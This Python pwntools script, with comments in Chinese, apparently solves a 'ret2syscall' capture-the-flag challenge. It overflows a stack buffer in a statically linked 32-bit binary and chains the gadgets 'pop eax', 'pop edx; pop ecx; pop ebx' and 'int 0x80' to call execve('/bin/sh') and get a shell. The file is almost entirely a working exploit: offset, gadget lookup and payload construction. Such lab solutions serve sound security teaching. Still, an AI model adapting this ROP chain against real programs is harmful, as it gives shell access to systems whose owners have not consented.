#!/usr/bin/env python3
"""ret2syscall —— 没有 system、shellcode 也被 NX 挡住，直接拼系统调用。

程序是静态链接的，里面有 /bin/sh 字符串，缺的只是寄存器：
    eax = 11 (execve)
    ebx = "/bin/sh"
    ecx = 0
    edx = 0
    int 0x80
把 gadget 串起来就能在 .text 段里“编程”。这个二进制里没有单独的
"pop ecx; ret"，但有 "pop edx; pop ecx; pop ebx; ret"，一次把三个参数一起摆好。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import ROP, flat, log

from common import load, launch, need, prove

BIN = "challenges/ret2syscall/rop"
RET_OFFSET = 0x6C + 4


def main() -> int:
    elf = load(BIN)
    binsh = next(elf.search(b"/bin/sh\x00"), None)
    log.info("静态链接，\"/bin/sh\" = %#x", binsh)

    rop = ROP(elf)
    pop_eax = rop.find_gadget(["pop eax", "ret"])[0]
    pop_edx_ecx_ebx = rop.find_gadget(["pop edx", "pop ecx", "pop ebx", "ret"])[0]
    int80 = rop.find_gadget(["int 0x80"])[0]
    need("pop eax; ret", pop_eax, 0x080BB196)
    need("pop edx; pop ecx; pop ebx; ret", pop_edx_ecx_ebx, 0x0806EB90)
    need("int 0x80", int80, 0x08049421)
    log.info("gadgets: pop eax=%#x, pop edx/ecx/ebx=%#x, int 0x80=%#x",
             pop_eax, pop_edx_ecx_ebx, int80)

    payload = flat(
        b"A" * RET_OFFSET,
        pop_eax, 11,                    # eax = execve
        pop_edx_ecx_ebx, 0, 0, binsh,   # edx=envp, ecx=argv, ebx=filename
        int80,
    )
    log.info("payload 长度 %d 字节", len(payload))

    sh = launch(BIN)
    sh.recvuntil(b"What do you plan to do?")
    sh.sendline(payload)
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
